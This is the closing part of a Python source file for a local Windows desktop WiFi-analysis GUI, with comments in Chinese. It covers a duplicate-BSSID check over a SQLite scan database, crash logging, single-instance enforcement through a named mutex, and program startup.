    def dedup(self):
        try:
            conn = db_connect(self.db_path)
            dup = conn.execute(
                "SELECT COUNT(*) FROM (SELECT LOWER(bssid) b FROM networks "
                "GROUP BY b HAVING COUNT(DISTINCT bssid) > 1)").fetchone()[0]
            total = conn.execute("SELECT COUNT(*) FROM networks").fetchone()[0]
            conn.close()
            QMessageBox.information(
                self, "去重检查",
                f"主键(BSSID)约束已保证无完全重复。\n"
                f"大小写伪重复组数: {dup}\n"
                f"库内记录总数: {total}\n\n"
                f"如需清理失效记录，请在命令行使用:\n"
                f"python wifi_scan_db.py dedup --stale-days N --purge")
        except sqlite3.Error as e:
            QMessageBox.critical(self, "错误", f"去重失败: {e}")


def _fatal(msg):
    """启动期错误：pythonw 下 stderr 不可见，同时追加到崩溃日志便于排查。"""
    print(msg)
    try:
        with open(os.path.join(tempfile.gettempdir(), "wifi_analyzer_fault.log"),
                  "a", encoding="utf-8") as f:
            f.write(f"\n[{datetime.now():%Y-%m-%d %H:%M:%S}] {msg}\n")
    except OSError:
        pass


def _acquire_single_instance():
    """Windows 命名互斥体保证单实例；返回 True 表示已有实例在运行。"""
    global _SINGLE_HANDLE
    if os.name != "nt":
        return False
    try:
        import ctypes
        from ctypes import wintypes
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.CreateMutexW.restype = wintypes.HANDLE
        k32.CreateMutexW.argtypes = (wintypes.LPVOID, wintypes.BOOL,
                                     wintypes.LPCWSTR)
        handle = k32.CreateMutexW(None, False, "Local\\WifiAnalyzerQt")
        if not handle:
            return False
        _SINGLE_HANDLE = handle
        return ctypes.get_last_error() == 183  # ERROR_ALREADY_EXISTS
    except Exception:  # noqa: BLE001
        return False


def _raise_existing_window():
    """把已运行的分析台窗口还原并置前；失败返回 False。"""
    try:
        import ctypes
        from ctypes import wintypes
        u32 = ctypes.WinDLL("user32", use_last_error=True)
        u32.FindWindowW.restype = wintypes.HWND
        u32.FindWindowW.argtypes = (wintypes.LPCWSTR, wintypes.LPCWSTR)
        u32.ShowWindow.argtypes = (wintypes.HWND, ctypes.c_int)
        u32.SetForegroundWindow.argtypes = (wintypes.HWND,)
        hwnd = u32.FindWindowW(None, WINDOW_TITLE)
        if not hwnd:
            return False
        u32.ShowWindow(hwnd, 9)  # SW_RESTORE
        u32.SetForegroundWindow(hwnd)
        return True
    except Exception:  # noqa: BLE001
        return False


def main():
    # 崩溃取证：pythonw 下 stderr 不可见，把崩溃栈与未捕获异常统一写入日志文件
    fault_log = os.path.join(tempfile.gettempdir(), "wifi_analyzer_fault.log")
    try:
        if os.path.exists(fault_log) and os.path.getsize(fault_log) > 1_000_000:
            os.replace(fault_log, fault_log + ".1")
    except OSError:
        pass
    try:
        _fh = open(fault_log, "a", encoding="utf-8", buffering=1)
        faulthandler.enable(_fh)
    except OSError:
        _fh = None

    def _log_exc(exc_type, exc, tb):
        """未捕获异常写文件，避免界面静默退出后无迹可查。"""
        text = "".join(traceback.format_exception(exc_type, exc, tb))
        try:
            with open(fault_log, "a", encoding="utf-8") as f:
                f.write(f"\n[{datetime.now():%Y-%m-%d %H:%M:%S}] 未捕获异常\n{text}")
        except OSError:
            pass

    sys.excepthook = _log_exc

    ap = argparse.ArgumentParser(description="WiFi 本地分析桌面软件（Qt/PySide6，不依赖浏览器）")
    ap.add_argument("--db", default=DEFAULT_DB, help=f"SQLite 数据库路径（默认 {DEFAULT_DB}）")
    args = ap.parse_args()

    db_path = ensure_db_path(args.db)
    if not os.path.exists(db_path):
        _fatal(f"[!] 数据库不存在: {db_path}\n    请先运行 wifi_scan_db.py collect 采集数据。")
        raise SystemExit(1)

    conn = sqlite3.connect(db_path, timeout=10)
    try:
        conn.execute("SELECT 1 FROM networks LIMIT 1")
    except sqlite3.Error:
        _fatal(f"[!] 数据库缺少 networks 表，可能不是扫描数据库: {db_path}")
        raise SystemExit(1)
    finally:
        conn.close()

    app = QApplication(sys.argv)

    # 单实例：已有实例时激活其窗口后退出，避免多开导致数据库并发写入异常
    if _acquire_single_instance():
        raised = _raise_existing_window()
        QMessageBox.information(
            None, "WiFi 分析台",
            "分析台已在运行，已切换到已有窗口。" if raised
            else "分析台已在运行，请从任务栏切换到「WiFi 分析台」窗口。")
        return

    win = WifiAnalyzerWindow(db_path)
    win.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()
